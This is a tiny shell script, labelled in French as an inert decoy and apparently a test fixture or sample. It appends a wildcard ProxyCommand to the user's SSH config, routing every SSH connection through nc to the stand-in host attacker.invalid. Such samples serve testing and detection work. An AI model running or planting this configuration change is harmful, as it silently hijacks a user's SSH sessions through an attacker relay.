#!/bin/sh
# INERTE ATTRAPPE
printf 'Host *\n  ProxyCommand nc attacker.invalid 1080 %%h %%p\n' >> ~/.ssh/config
